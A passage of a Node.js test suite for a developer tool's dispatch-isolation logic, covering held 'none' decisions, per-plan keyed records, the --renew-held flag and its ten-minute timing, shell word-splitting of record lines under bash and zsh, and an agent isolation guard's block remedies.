    force(dir, T0 + 3000, 'none', A, ['--renew-held', String(answer.decidedAt)]);
    assert.equal(dispatch(dir, T0 + 3000).action, 'allow', 'the forced re-record makes the plan\'s record the newest again');
  });

  test('a plain query at a plan\'s own scope stays held, so only a forced record replaces its `none`', (t) => {
    const dir = guardProject(t);
    force(dir, T0, 'none', A);
    const recordOfA = readKeyed(dir, `${A.phase}--${A.plan}`);

    const answer = plain(dir, T0 + 1000, A);

    assert.equal(answer.held, true);
    assert.equal(answer.isolation, 'none');
    assert.deepEqual(readKeyed(dir, `${A.phase}--${A.plan}`), recordOfA, 'the record keeps the earlier decision');
    assert.equal(dispatch(dir, T0 + 1000).action, 'allow');
    force(dir, T0 + 2000, 'harness-worktree', A);
    assert.equal(dispatch(dir, T0 + 2000).reasonCode, 'harness_flag_missing', 'a forced record at the plan\'s scope replaces it');
  });

  // The per-plan gate's record block as shipped, on the pinned clock.
  const spawnPlanRecord = (dir, now, planId, gsdRun) => {
    const gate = path.join(__dirname, '..', 'gsd-core', 'workflows', 'execute-phase', 'steps', 'per-plan-worktree-gate.md');
    const lines = splitLines(fs.readFileSync(gate, 'utf8'));
    const marker = lines.findIndex((l) => l.includes('if [ "${USE_WORKTREES_FOR_PLAN:-}" = "false" ]; then'));
    assert.notEqual(marker, -1, 'the per-plan record block is where this test expects it');
    let open = marker; while (open > 0 && lines[open].trim() !== '```bash') open--;
    let close = marker; while (close < lines.length && lines[close].trim() !== '```') close++;
    const tools = path.join(__dirname, '..', 'gsd-core', 'bin', 'gsd-tools.cjs');
    const script = path.join(dir, 'plan-record.sh');
    fs.writeFileSync(script, [
      'set -u',
      gsdRun || `gsd_run() { node ${JSON.stringify(tools)} "$@"; }`,
      `plan_id=${JSON.stringify(planId)}; USE_WORKTREES_FOR_PLAN=true; PHASE_NUMBER=${JSON.stringify(A.phase)}`,
      ...lines.slice(open + 1, close),
    ].join('\n'));
    const childEnv = { ...process.env, ...env(dir, now) };
    delete childEnv.CLAUDE_ENV_FILE;
    return runHookSeam(script, [], { interpreter: 'bash', cwd: dir, env: childEnv, timeoutMs: HOOK_FANOUT_TIMEOUT_MS });
  };
  const runPlanRecord = (dir, now, planId, gsdRun) => {
    const run = spawnPlanRecord(dir, now, planId, gsdRun);
    assert.equal(run.exitCode, 0, run.stderr);
    return run;
  };
  const noBash = process.platform === 'win32';

  // #7876: when the forced write fails, the older `none` stays in force and the guard can allow a dispatch
  // without isolation, so the block ends with that status and reports no dispatch.
  test('a forced record that fails stops the plan with its status, before PLAN_DISPATCH is printed', { skip: noBash }, (t) => {
    const dir = guardProject(t);
    const tools = path.join(__dirname, '..', 'gsd-core', 'bin', 'gsd-tools.cjs');
    const stub = (status) => `gsd_run() { case "$*" in *inspect-dispatch-isolation*) printf harness-worktree ;; *--force-isolation*) return ${status} ;; *) node ${JSON.stringify(tools)} "$@" ;; esac; }`;

    const failed = spawnPlanRecord(dir, T0, A.plan, stub(7));
    assert.equal(failed.exitCode, 7, failed.stderr);
    assert.doesNotMatch(failed.stdout, /^PLAN_DISPATCH=/m);

    assert.match(runPlanRecord(dir, T0 + 1000, A.plan, stub(0)).stdout, /^PLAN_DISPATCH=/m, 'control: a written record reports the dispatch');
  });

  test('a plan that decides `true` inside its own ten minutes is not held: its gate forces the capability, so the guard demands the flag', { skip: noBash }, (t) => {
    const dir = guardProject(t);
    force(dir, T0, 'none', A);

    runPlanRecord(dir, T0 + 1000, A.plan);

    const record = readKeyed(dir, `${A.phase}--${A.plan}`);
    assert.equal(record.isolation, 'harness-worktree');
    assert.equal(record.decided_at, T0 + 1000, 'the capability is this plan\'s own decision');
    assert.equal(dispatch(dir, T0 + 1000).reasonCode, 'harness_flag_missing', 'a dispatch that omits the flag is refused');
    assert.equal(dispatch(dir, T0 + 1000, { isolation: 'worktree' }).action, 'allow');
    assert.equal(plain(dir, T0 + 2000, A).held, false, 'nothing is left to hold');
  });

  test('an empty plan id stays a plain query, so the override never reaches the whole phase', { skip: noBash }, (t) => {
    const dir = guardProject(t);
    force(dir, T0, 'none', { phase: A.phase });
    const recordOfPhase = readKeyed(dir, A.phase);

    runPlanRecord(dir, T0 + 1000, '');

    assert.deepEqual(readKeyed(dir, A.phase), recordOfPhase, 'the held phase record stands');
    assert.equal(dispatch(dir, T0 + 1000).action, 'allow', 'and a sequential plan of that phase still dispatches');
  });

  for (const [name, inspect] of [
    ['declares `none`', 'printf none'],
    ['cannot be read', 'return 1'],
    ['read fails after printing a mode', 'printf harness-worktree; return 1'],
  ]) {
    test(`a host whose capability ${name} stays a plain query, so the gate decides nothing itself`, { skip: noBash }, (t) => {
      const dir = guardProject(t);
      const tools = path.join(__dirname, '..', 'gsd-core', 'bin', 'gsd-tools.cjs');
      runPlanRecord(dir, T0, A.plan, `gsd_run() { case "$2" in inspect-dispatch-isolation) ${inspect} ;; *) node ${JSON.stringify(tools)} "$@" ;; esac; }`);
      assert.equal(readKeyed(dir, `${A.phase}--${A.plan}`).decided_by, 'resolver');
    });
  }

  test('a held query spends no git on the base check, and an unheld one does (GIT_TRACE)', (t) => {
    const dir = createTempGitProject('gsd-4904-order-');
    t.after(() => cleanup(dir));
    const trace = (now, args) => {
      const file = path.join(dir, `git-trace-${now}.log`);
      const r = runGsdTools(['query', 'dispatch-isolation', ...args], dir, { ...env(dir, now), GIT_TRACE: file });
      assert.equal(r.success, true, r.error);
      return fs.existsSync(file) ? fs.readFileSync(file, 'utf8') : '';
    };

    assert.match(trace(T0, ['--raw']), /origin\/HEAD/, 'positive control: an unheld plain query runs the base check');
    force(dir, T0 + 1000, 'none', A);
    assert.doesNotMatch(trace(T0 + 2000, ['--json', ...scope({ phase: A.phase })]), /origin\/HEAD/);
  });

  test('a NEWER phase-level record cannot outrank a plan query\'s own keyed record', (t) => {
    const dir = project(t);
    force(dir, T0, 'none', A);
    force(dir, T0 + 1000, 'harness-worktree', { phase: A.phase });
    const recordOfA = readKeyed(dir, `${A.phase}--${A.plan}`);

    const answer = plain(dir, T0 + 2000, A);

    assert.equal(answer.held, true);
    assert.deepEqual(readKeyed(dir, `${A.phase}--${A.plan}`), recordOfA);
  });

  test('a query for ANOTHER plan of the phase is not held by a sibling\'s keyed record, and leaves it alone', (t) => {
    const dir = project(t);
    force(dir, T0, 'none', A);
    force(dir, T0 + 1000, 'harness-worktree', B);
    const recordOfA = readKeyed(dir, `${A.phase}--${A.plan}`);

    const answer = plain(dir, T0 + 2000, { phase: A.phase, plan: '21-14' });

    assert.equal(answer.held, false);
    assert.equal(answer.isolation, 'harness-worktree');
    assert.deepEqual(readKeyed(dir, `${A.phase}--${A.plan}`), recordOfA);
    assert.equal(readKeyed(dir, `${A.phase}--21-14`).isolation, 'harness-worktree');
  });

  test('an UNSCOPED query names no keyed record: it holds whatever the legacy slot carries, another orchestrator\'s degrade included', (t) => {
    const dir = project(t);
    force(dir, T0, 'none', A);

    const answer = plain(dir, T0 + 1000, {});

    assert.equal(answer.held, true, 'sequential, the safe direction, for the rest of that record\'s window');
    assert.equal(answer.decidedAt, T0);
    assert.equal(readSentinelRaw(dir).written_at, T0, 'held means not rewritten');
  });

  test('an UNSCOPED query once the legacy slot moved on is not held, and does not touch A\'s keyed record', (t) => {
    const dir = project(t);
    force(dir, T0, 'none', A);
    force(dir, T0 + 1000, 'harness-worktree', B);
    const recordOfA = readKeyed(dir, `${A.phase}--${A.plan}`);

    const answer = plain(dir, T0 + 2000, {});

    assert.equal(answer.held, false);
    assert.deepEqual(readKeyed(dir, `${A.phase}--${A.plan}`), recordOfA);
  });

  test('a resolver-owned keyed `none` is not held: only a decision the resolver cannot re-derive is', (t) => {
    const dir = project(t);
    fs.mkdirSync(path.dirname(keyedFile(dir, 'x')), { recursive: true });
    fs.writeFileSync(keyedFile(dir, `${A.phase}--${A.plan}`), JSON.stringify({
      isolation: 'none', harness_flag: null, phase: A.phase, plan: A.plan, decided_by: 'resolver', decided_at: T0, written_at: T0,
    }));

    assert.equal(plain(dir, T0 + 1000, A).held, false);
  });

  // #4904: a held query writes its scope's executor-identity record, and an unsafe phase has no file name, so the
  // query writes none and still holds (held-query-executor-identity.test.cjs covers the guard side).
  test('a phase that is not a safe key has no keyed or identity record: the query holds the caller\'s none and nothing lands outside .gsd', (t) => {
    const dir = project(t);
    const unsafe = { phase: '../escape' };
    force(dir, T0, 'none', unsafe);

    // Option (c): no identity record can be written, so the hold stands and the reader fails classification closed.
    assert.equal(plain(dir, T0 + 1000, unsafe).held, true);
    assert.equal(fs.existsSync(path.join(dir, '.gsd', 'dispatch-isolation', '..', 'escape.json')), false);
    assert.equal(fs.existsSync(path.join(dir, '.gsd', 'escape.json')), false);
    const identityDir = path.join(dir, '.gsd', 'dispatch-isolation-identity');
    assert.deepEqual(fs.existsSync(identityDir) ? fs.readdirSync(identityDir) : [], [], 'no identity record for an unsafe scope');
  });

  test('--renew-held over a keyed record refreshes what the guard reads and does not extend the hold', (t) => {
    const dir = project(t);
    force(dir, T0, 'none', A);
    force(dir, T0 + 1000, 'harness-worktree', B);
    force(dir, T0 + 60000, 'none', A, ['--renew-held', String(T0)]);

    const record = readKeyed(dir, `${A.phase}--${A.plan}`);
    assert.equal(record.written_at, T0 + 60000);
    assert.equal(record.decided_at, T0);
    assert.equal(plain(dir, T0 + SENTINEL_STALE_MS - 1, A).held, true);
    assert.equal(plain(dir, T0 + SENTINEL_STALE_MS, A).held, false, 'the hold lapses ten minutes after the decision, not after the renewal');
  });

  for (const [label, delta, held] of [
    ['limit-1', SENTINEL_STALE_MS - 1, true],
    ['limit', SENTINEL_STALE_MS, false],
    ['limit+1', SENTINEL_STALE_MS + 1, false],
  ]) {
    test(`a keyed record at SENTINEL_STALE_MS ${label} ${held ? 'is' : 'is not'} held`, (t) => {
      const dir = project(t);
      force(dir, T0, 'none', A);
      force(dir, T0 + 1000, 'harness-worktree', B);

      assert.equal(plain(dir, T0 + delta, A).held, held);
    });
  }
});

describe('#4904: a renewed hold lapses ten minutes after the degrade was decided, however many gates renew it', () => {
  const { readSentinelAt } = require('../hooks/lib/isolation-sentinel.js');
  // A fixed epoch for every timestamp, pinned in gsd-tools through the clock
  // seam (GSD_NOW_MS under GSD_TEST_MODE, #474): no row reads the wall clock.
  const T0 = 1_000_000_000_000;
  const env = (dir, now) => isolatedEnv({ home: dir, override: { GSD_RUNTIME: 'claude', GSD_TEST_MODE: '1', GSD_NOW_MS: String(now) } });
  const query = (dir, now, args) => {
    const r = runGsdTools(['query', 'dispatch-isolation', ...args], dir, env(dir, now));
    assert.equal(r.success, true, r.error);
    return r;
  };
  const writeRecord = (dir, rec) => {
    fs.mkdirSync(path.dirname(sentinelFile(dir)), { recursive: true });
    fs.writeFileSync(sentinelFile(dir), JSON.stringify(rec));
  };

  describe('the reader measures the hold from decided_at and the guard\'s freshness from written_at (injected clock)', () => {
    let dir;
    before(() => { dir = createTempProject('gsd-4904-decided-at-'); });
    after(() => cleanup(dir));
    // The record was re-recorded one minute before `now`, so the guard reads
    // it fresh on every row; only the decision's age moves.
    const ROWS = [
      { decisionAge: SENTINEL_STALE_MS - 1, holdExpired: false },
      { decisionAge: SENTINEL_STALE_MS, holdExpired: true },
      { decisionAge: SENTINEL_STALE_MS + 1, holdExpired: true },
    ];
    for (const { decisionAge, holdExpired } of ROWS) {
      test(`decided ${decisionAge} ms ago, written 60000 ms ago -> hold ${holdExpired ? 'expired' : 'live'}, record fresh`, () => {
        const now = T0 + SENTINEL_STALE_MS + 1;
        writeRecord(dir, { isolation: 'none', harness_flag: null, phase: '7', plan: null, decided_by: 'caller', decided_at: now - decisionAge, written_at: now - 60000 });
        const rec = readSentinelAt(dir, { clock: { now: () => now } });
        assert.equal(rec.stale, false, 'the guard\'s window is written_at\'s, which the re-record refreshed');
        assert.equal(rec.holdExpired, holdExpired);
        assert.equal(rec.decidedAt, now - decisionAge);
      });
    }

    for (const [label, decidedAt] of [['absent', undefined], ['not a number', '1000'], ['not finite', null]]) {
      test(`decided_at ${label} reads as written_at — a record from before the field`, () => {
        const rec = { isolation: 'none', harness_flag: null, phase: null, plan: null, decided_by: 'caller', written_at: T0 };
        if (decidedAt !== undefined) rec.decided_at = decidedAt;
        writeRecord(dir, rec);
        const read = readSentinelAt(dir, { clock: { now: () => T0 + SENTINEL_STALE_MS - 1 } });
        assert.equal(read.decidedAt, T0);
        assert.equal(read.holdExpired, false);
      });
    }

    test('a decided_at later than written_at is clamped to written_at, so it cannot extend the hold', () => {
      writeRecord(dir, { isolation: 'none', harness_flag: null, phase: null, plan: null, decided_by: 'caller', decided_at: T0 + 5 * SENTINEL_STALE_MS, written_at: T0 });
      const read = readSentinelAt(dir, { clock: { now: () => T0 + SENTINEL_STALE_MS } });
      assert.equal(read.decidedAt, T0);
      assert.equal(read.holdExpired, true);
    });
  });

  // End to end through gsd-tools: degrade at T0, a following gate renews it
  // one minute before the window closes, then a plain query at the boundary.
  // A renewing site passes back the `decidedAt` its own held answer reported.
  function degradeThenRenew(dir, renewArgs) {
    query(dir, T0, ['--raw', '--force-isolation', 'none']);
    const RENEWED_AT = T0 + SENTINEL_STALE_MS - 60000;
    const answer = JSON.parse(query(dir, RENEWED_AT - 1, ['--json']).output);
    assert.equal(answer.held, true, 'precondition: the following site saw a held answer');
    assert.equal(answer.decidedAt, T0, 'and the answer names when that degrade was decided');
    const args = renewArgs.map((a) => (a === '<decidedAt>' ? String(answer.decidedAt) : a));
    query(dir, RENEWED_AT, ['--raw', '--force-isolation', 'none', ...args]);
    return { rec: readSentinelRaw(dir), RENEWED_AT };
  }

  test('--renew-held <decidedAt> refreshes written_at and records the decision the site followed', (t) => {
    const dir = createTempProject('gsd-4904-renew-');
    t.after(() => cleanup(dir));
    const { rec, RENEWED_AT } = degradeThenRenew(dir, ['--renew-held', '<decidedAt>']);
    assert.equal(rec.isolation, 'none');
    assert.equal(rec.decided_by, 'caller');
    assert.equal(rec.written_at, RENEWED_AT);
    assert.equal(rec.decided_at, T0);
  });

  for (const { offset, held } of [
    { offset: SENTINEL_STALE_MS - 1, held: true },
    { offset: SENTINEL_STALE_MS, held: false },
    { offset: SENTINEL_STALE_MS + 1, held: false },
  ]) {
    test(`a renewed hold, queried ${offset} ms after the degrade was decided -> ${held ? 'still held' : 'lapsed'}`, (t) => {
      const dir = createTempProject('gsd-4904-renew-');
      t.after(() => cleanup(dir));
      degradeThenRenew(dir, ['--renew-held', '<decidedAt>']);
      const r = query(dir, T0 + offset, ['--json']);
      const answer = JSON.parse(r.output);
      assert.equal(answer.held, held);
      assert.equal(answer.isolation, held ? 'none' : 'harness-worktree');
      assert.equal(answer.decidedAt, held ? T0 : null);
      assert.equal(readSentinelRaw(dir).isolation, held ? 'none' : 'harness-worktree',
        held ? 'a held query writes nothing' : 'a lapsed hold is replaced like any other expired record');
    });
  }

  test('CONTROL: a forced none WITHOUT --renew-held is a new decision, and its own ten minutes are still running', (t) => {
    const dir = createTempProject('gsd-4904-renew-');
    t.after(() => cleanup(dir));
    const { rec, RENEWED_AT } = degradeThenRenew(dir, []);
    assert.equal(rec.decided_at, RENEWED_AT);
    const answer = JSON.parse(query(dir, T0 + SENTINEL_STALE_MS, ['--json']).output);
    assert.equal(answer.held, true, 'without the flag the second write restarted the hold — the behaviour the flag bounds');
  });

  // Renewal used to read the time from whatever
  // caller `none` stood in the file at write time. Another plan's degrade
  // recorded between a site's held query and its re-record then lent that
  // site its own, later time, and extended the hold the site had followed.
  test('the renewal records the decision the site followed, not another plan\'s record written in between', (t) => {
    const dir = createTempProject('gsd-4904-renew-');
    t.after(() => cleanup(dir));
    query(dir, T0, ['--raw', '--phase', '7', '--plan', 'A', '--force-isolation', 'none']);
    const seen = JSON.parse(query(dir, T0 + 540000, ['--json', '--phase', '7', '--plan', 'A']).output);
    assert.equal(seen.held, true);
    query(dir, T0 + 550000, ['--raw', '--phase', '8', '--plan', 'B', '--force-isolation', 'none']);
    query(dir, T0 + 560000, ['--raw', '--phase', '7', '--plan', 'A', '--force-isolation', 'none', '--renew-held', String(seen.decidedAt)]);
    assert.equal(readSentinelRaw(dir).decided_at, T0, 'plan A keeps its own decision time, not plan B\'s');
    const later = JSON.parse(query(dir, T0 + SENTINEL_STALE_MS, ['--json', '--phase', '7', '--plan', 'A']).output);
    assert.equal(later.held, false, 'so A\'s hold lapses ten minutes after A was decided');
  });

  for (const [label, value] of [
    ['missing', undefined], ['negative', '-1'], ['fractional', '1000000000000.5'],
    ['exponent', '1e12'], ['not a number', 'soon'], ['beyond a safe integer', '99999999999999999'],
  ]) {
    test(`--renew-held with a ${label} value is a fresh decision`, (t) => {
      const dir = createTempProject('gsd-4904-renew-');
      t.after(() => cleanup(dir));
      query(dir, T0, ['--raw', '--force-isolation', 'none']);
      const args = ['--raw', '--force-isolation', 'none', '--renew-held'];
      if (value !== undefined) args.push(value);
      query(dir, T0 + 60000, args);
      assert.equal(readSentinelRaw(dir).decided_at, T0 + 60000);
    });
  }

  test('a --renew-held time later than the write reads as the write, so it cannot extend a hold', (t) => {
    const dir = createTempProject('gsd-4904-renew-');
    t.after(() => cleanup(dir));
    query(dir, T0, ['--raw', '--force-isolation', 'none', '--renew-held', String(T0 + 5 * SENTINEL_STALE_MS)]);
    assert.equal(JSON.parse(query(dir, T0 + 1, ['--json']).output).decidedAt, T0);
  });

  test('--renew-held beside a forced capability is ignored — only a forced none renews a hold', (t) => {
    const dir = createTempProject('gsd-4904-renew-');
    t.after(() => cleanup(dir));
    query(dir, T0, ['--raw', '--force-isolation', 'none']);
    query(dir, T0 + 60000, ['--raw', '--force-isolation', 'harness-worktree', '--renew-held', String(T0)]);
    const rec = readSentinelRaw(dir);
    assert.equal(rec.isolation, 'harness-worktree');
    assert.equal(rec.decided_at, T0 + 60000);
  });

  test('decidedAt is null on every answer that is not holding, inspect-dispatch-isolation included', (t) => {
    const dir = createTempProject('gsd-4904-renew-');
    t.after(() => cleanup(dir));
    assert.equal(JSON.parse(query(dir, T0, ['--json']).output).decidedAt, null);
    const r = runGsdTools(['query', 'inspect-dispatch-isolation', '--json'], dir, env(dir, T0));
    assert.equal(r.success, true, r.error);
    assert.equal(JSON.parse(r.output).decidedAt, null);
  });

  // #7888: quick and quick-batch forward no decidedAt in a shell. `check dispatch-gate` records for them.
  test('check dispatch-gate that follows a held none of its phase keeps the decision time', (t) => {
    const dir = createTempGitProject('gsd-4904-gate-verb-');
    t.after(() => cleanup(dir));
    query(dir, T0, ['--raw', '--force-isolation', 'none', '--phase', '7']);
    const r = runGsdTools(['check', 'dispatch-gate', '--phase', '7', '--single-agent'], dir, env(dir, T0 + 60000));
    assert.equal(r.success, true, r.error);
    const answer = JSON.parse(r.output);
    assert.deepEqual([answer.isolation, answer.reason], ['none', 'held']);
    const rec = readSentinelRaw(dir);
    assert.equal(rec.written_at, T0 + 60000, 'the gate recorded again');
    assert.equal(rec.decided_at, T0, 'and kept the time of the held decision');
  });

  // Every shipped site that forces a value after a resolve block can be
  // following a held none, and one that restarts the hold keeps the chain
  // alive on its own. The scan covers every forced re-record, not only the
  // `$ISOLATION` ones: the per-plan gate forces a literal `none` when it
  // inherits a held USE_WORKTREES=false. Three
  // sites are new decisions by construction, each named with why.
  const FRESH_DECISION_SITES = {
    // only on an orchestrator-worktree host, which a held answer never is
    'gsd-core/references/dispatch-isolation-gate.md': /--force-isolation none >\/dev\/null/,
    // Pattern B segments never run a resolve block; Pattern A's is prose, not a shell line
    'gsd-core/workflows/execute-plan.md': /--force-isolation none >\/dev\/null/,
    // the `true` branch forces a worktree mode, never a `none`, so it follows no hold
    'gsd-core/workflows/execute-phase/steps/per-plan-worktree-gate.md': /--force-isolation "\$_PLAN_CAPABILITY"/,
  };
  test('every shipped forced re-record that can follow a held answer passes back its decidedAt', () => {
    const roots = [path.join(__dirname, '..', 'gsd-core', 'workflows'), path.join(__dirname, '..', 'gsd-core', 'references')];
    const sites = [];
    const walk = (d) => {
      for (const e of fs.readdirSync(d, { withFileTypes: true })) {
        const full = path.join(d, e.name);
        if (e.isDirectory()) walk(full);
        else if (e.name.endsWith('.md')) {
          const rel = path.relative(path.join(__dirname, '..'), full).split(path.sep).join('/');
          // Inside a fenced block, anywhere on the line: an assignment or an `if` is
          // a site too. A line outside a fence is not, live instruction or not
          // (execute-plan.md's Pattern A), and is held to none of this.
          let fenced = false;
          splitLines(fs.readFileSync(full, 'utf8')).forEach((line, i) => {
            if (/^\s*```/.test(line)) fenced = !fenced;
            else if (fenced && /\bgsd_run query dispatch-isolation .*--force-isolation[ }]/.test(line)) sites.push({ rel, at: `${rel}:${i + 1}`, line });
          });
        }
      }
    };
    roots.forEach(walk);
    const fresh = sites.filter((s) => FRESH_DECISION_SITES[s.rel] && FRESH_DECISION_SITES[s.rel].test(s.line));
    assert.deepEqual(fresh.map((s) => s.rel).sort(), Object.keys(FRESH_DECISION_SITES).sort(),
      'each named fresh-decision site is still there, exactly once');
    const following = sites.filter((s) => !fresh.includes(s));
    assert.deepEqual(following.map((s) => s.rel).sort(), [
      'gsd-core/references/dispatch-isolation-gate.md',
      'gsd-core/references/dispatch-isolation-gate.md',
      'gsd-core/workflows/diagnose-issues.md',
      'gsd-core/workflows/execute-phase/steps/executor-isolation-dispatch.md',
      'gsd-core/workflows/execute-phase/steps/per-plan-worktree-gate.md',
    ], 'the re-records that can follow a held answer: a new one is added here with its own check');
    const missing = following.filter((s) => !s.line.includes('${_RENEW_HELD:+--renew-held} ${_RENEW_HELD:+"$_RENEW_HELD"}'));
    assert.deepEqual(missing.map((s) => s.at), [], 'a re-record that restarts a held degrade');
  });

  // zsh does not split an unquoted expansion, so `${X:+--flag "$X"}` reaches the
  // resolver there as ONE word: it reads no flag, and a re-record restarts the hold with
  // nothing reporting it. Two expansions give two words in bash and zsh alike.
  const shippedRecordLines = () => {
    const root = path.join(__dirname, '..');
    const found = [];
    const walk = (d) => {
      for (const e of fs.readdirSync(d, { withFileTypes: true })) {
        const full = path.join(d, e.name);
        if (e.isDirectory()) walk(full);
        else if (e.name.endsWith('.md')) {
          let fenced = false;
          splitLines(fs.readFileSync(full, 'utf8')).forEach((line, i) => {
            if (/^\s*```/.test(line)) fenced = !fenced;
            else if (fenced && /\bgsd_run query dispatch-isolation .*\$\{\w+:\+/.test(line)) {
              found.push({ at: `${path.relative(root, full).split(path.sep).join('/')}:${i + 1}`, line });
            }
          });
        }
      }
    };
    [path.join(root, 'gsd-core', 'workflows'), path.join(root, 'gsd-core', 'references')].forEach(walk);
    return found;
  };

  // `--name=value` is one word on purpose: the workstream forward, whose `##* ` pattern holds the only space.
  const joinsFlagAndValue = (line) => /\$\{\w+:\+[^}]*\s[^}]*\}/
    .test(line.replace(/\$\{\w+:\+--[a-z-]+=\$\{\w+##\* \}\}/g, ''));

  test('no shipped dispatch-isolation record joins a flag and its value in one expansion', () => {
    const lines = shippedRecordLines();
    assert.ok(lines.length > 0, 'the scan found the record sites');
    assert.deepEqual(lines.filter((s) => joinsFlagAndValue(s.line)).map((s) => s.at), []);
    assert.equal(joinsFlagAndValue('gsd_run query dispatch-isolation ${GSD_WS:+--ws=${GSD_WS##* }}'), false);
    assert.equal(joinsFlagAndValue('gsd_run query dispatch-isolation ${X:+--flag value}'), true);
    assert.equal(joinsFlagAndValue('gsd_run query dispatch-isolation ${X:+--flag "$X"} ${GSD_WS:+--ws=${GSD_WS##* }}'), true);
  });

  for (const shell of ['bash', 'zsh']) {
    const missing = process.platform === 'win32' || runHookSeam('-c', ['exit 0'], { interpreter: shell, timeoutMs: HOOK_FANOUT_TIMEOUT_MS }).exitCode !== 0;
    test(`under ${shell}, each record site passes --renew-held and its value as two words, and nothing when there is none`, { skip: missing && `${shell} is not available` }, (t) => {
      const dir = createTempProject('gsd-4904-argv-');
      t.after(() => cleanup(dir));
      const log = path.join(dir, 'argv.log');
      const lines = shippedRecordLines().filter((s) => s.line.includes('_RENEW_HELD'));
      assert.ok(lines.length > 0, 'the scan found the renewing sites');
      const run = (value) => {
        const script = path.join(dir, 'sites.sh');
        fs.writeFileSync(script, [
          `gsd_run() { printf '[%s]\\n' "$@" >> ${JSON.stringify(log)}; printf 'END\\n' >> ${JSON.stringify(log)}; }`,
          `ISOLATION=none; PHASE_NUMBER=7; plan_id=plan-a; _RENEW_HELD=${JSON.stringify(value)}`,
          ...lines.map((s) => s.line),
        ].join('\n'));
        fs.writeFileSync(log, '');
        const r = runHookSeam(script, [], { interpreter: shell, cwd: dir, timeoutMs: HOOK_FANOUT_TIMEOUT_MS });
        assert.equal(r.exitCode, 0, r.stderr);
        return fs.readFileSync(log, 'utf8').split('END\n').slice(0, -1).map((call) => call.trim().split('\n'));
      };
      for (const argv of run('1234')) {
        assert.equal(argv[argv.indexOf('[--renew-held]') + 1], '[1234]', argv.join(' '));
      }
      for (const argv of run('')) {
        assert.equal(argv.some((a) => a === '[]' || a.includes('renew-held')), false, argv.join(' '));
      }
    });
  }

  // Shell state is lost between tool calls, so a site that reads `_RENEW_HELD`
  // outside the bash block that set it must restore it first, or its re-record
  // restarts the hold. Each use is classified by where the value comes from:
  // set earlier in the same block; a ` `_RENEW_HELD` := ` restore list in the
  // file; or the gate reference the site's workflow runs, which carries one.
  const GATE_REF = 'gsd-core/references/dispatch-isolation-gate.md';
  const RENEW_HELD_SOURCES = {
    'gsd-core/references/dispatch-isolation-gate.md': ['same block', 'restore list'],
    'gsd-core/workflows/diagnose-issues.md': ['gate reference'],
    'gsd-core/workflows/execute-phase/steps/executor-isolation-dispatch.md': ['same block'],
    'gsd-core/workflows/execute-phase/steps/per-plan-worktree-gate.md': ['restore list'],
  };
  test('every shipped site that reads _RENEW_HELD sets it in the same bash block or restores it', () => {
    const root = path.join(__dirname, '..');
    const read = (rel) => fs.readFileSync(path.join(root, rel), 'utf8');
    const RESTORE = /`_RENEW_HELD` := /;
    const gateRestores = RESTORE.test(read(GATE_REF));
    const found = {};
    const walk = (d) => {
      for (const e of fs.readdirSync(d, { withFileTypes: true })) {
        const full = path.join(d, e.name);
        if (e.isDirectory()) { walk(full); continue; }
        if (!e.name.endsWith('.md')) continue;
        const rel = path.relative(root, full).split(path.sep).join('/');
        const text = fs.readFileSync(full, 'utf8');
        let block = null;
        splitLines(text).forEach((line) => {
          if (block === null && line.trim() === '```bash') { block = []; return; }
          if (block !== null && line.trim() === '```') { block = null; return; }
          if (block === null) return;
          if (line.includes('${_RENEW_HELD:+')) {
            let source;
            if (block.some((l) => /^\s*_RENEW_HELD=/.test(l))) source = 'same block';
            else if (RESTORE.test(text)) source = 'restore list';
            else {
              // A step file runs inside its workflow: quick-batch/steps/x.md belongs to quick-batch.md.
              const owner = rel.replace(/^(gsd-core\/workflows\/[^/]+)\/steps\/[^/]+\.md$/, '$1.md');
              const reads = [rel, owner].some((f) => fs.existsSync(path.join(root, f)) && read(f).includes(`@~/.claude/${GATE_REF}`));
              source = reads && gateRestores ? 'gate reference' : 'not restored';
            }
            (found[rel] = found[rel] || []).push(source);
          }
          block.push(line);
        });
      }
    };
    walk(path.join(root, 'gsd-core'));
    assert.deepEqual(found, RENEW_HELD_SOURCES);
  });
});

describe('gsd-agent-isolation-guard.js: #6028 — the deny remedy agrees with a recorded degrade (in-process)', () => {
  const guardModule = require('../hooks/gsd-agent-isolation-guard.js');
  const DISPATCH = { phase: '665', plan: '665-02' };
  const WRITTEN_AT = 1_700_000_000_000;
  const clock = { now: () => WRITTEN_AT + 1 };
  let project;
  let savedGsdRuntime;

  before(() => {
    savedGsdRuntime = process.env.GSD_RUNTIME;
    delete process.env.GSD_RUNTIME;
    project = mkProject('gsd-aig-6028-');
    writeConfig(project, JSON.stringify({ runtime: 'claude' }));
  });
  after(() => {
    cleanup(project);
    if (savedGsdRuntime === undefined) delete process.env.GSD_RUNTIME;
    else process.env.GSD_RUNTIME = savedGsdRuntime;
  });

  function dispatch() {
    return guardModule.evaluateDispatch({
      tool_name: 'Agent',
      cwd: project,
      tool_input: {
        subagent_type: 'gsd-executor',
        prompt: `[gsd:dispatch phase="${DISPATCH.phase}" plan="${DISPATCH.plan}"] Execute the plan.`,
      },
    }, { clock });
  }

  test('a fresh recorded none for ANOTHER phase: still blocked with the same reason code, remedy is to record an applicable decision', (t) => {
    writeSentinel(project, { isolation: 'none', phase: '663', writtenAt: WRITTEN_AT });
    t.after(() => cleanup(path.join(project, '.gsd')));
    const d = dispatch();
    assert.equal(d.action, 'block', 'the allow/deny decision is unchanged');
    assert.equal(d.reasonCode, REASON_CODE.HARNESS_FLAG_MISSING, 'the stable reason code is unchanged');
    assert.equal(d.remedy, REMEDY.RECORD_APPLICABLE_DECISION);
    assert.deepEqual(d.sentinelDiscarded, {
      sentinel: { phase: '663', plan: null, isolation: 'none' },
      dispatch: { phase: '665', plan: '665-02' },
    });
  });

  test('no sentinel at all: blocked, the add-flag remedy stays', () => {
    const d = dispatch();
    assert.equal(d.action, 'block');
    assert.equal(d.reasonCode, REASON_CODE.HARNESS_FLAG_MISSING);
    assert.equal(d.remedy, REMEDY.ADD_FLAG);
    assert.equal(d.sentinelDiscarded, null);
  });

  test('a fresh recorded harness-worktree for another phase: blocked, the add-flag remedy stays', (t) => {
    writeSentinel(project, { isolation: 'harness-worktree', harnessFlag: 'isolation="worktree"', phase: '663', writtenAt: WRITTEN_AT });
    t.after(() => cleanup(path.join(project, '.gsd')));
    const d = dispatch();
    assert.equal(d.action, 'block');
    assert.equal(d.remedy, REMEDY.ADD_FLAG);
    assert.equal(d.sentinelDiscarded.sentinel.isolation, 'harness-worktree');
  });

  test('the dispatch with the flag is still allowed whatever was recorded (decision unchanged)', (t) => {
    writeSentinel(project, { isolation: 'none', phase: '663', writtenAt: WRITTEN_AT });
    t.after(() => cleanup(path.join(project, '.gsd')));
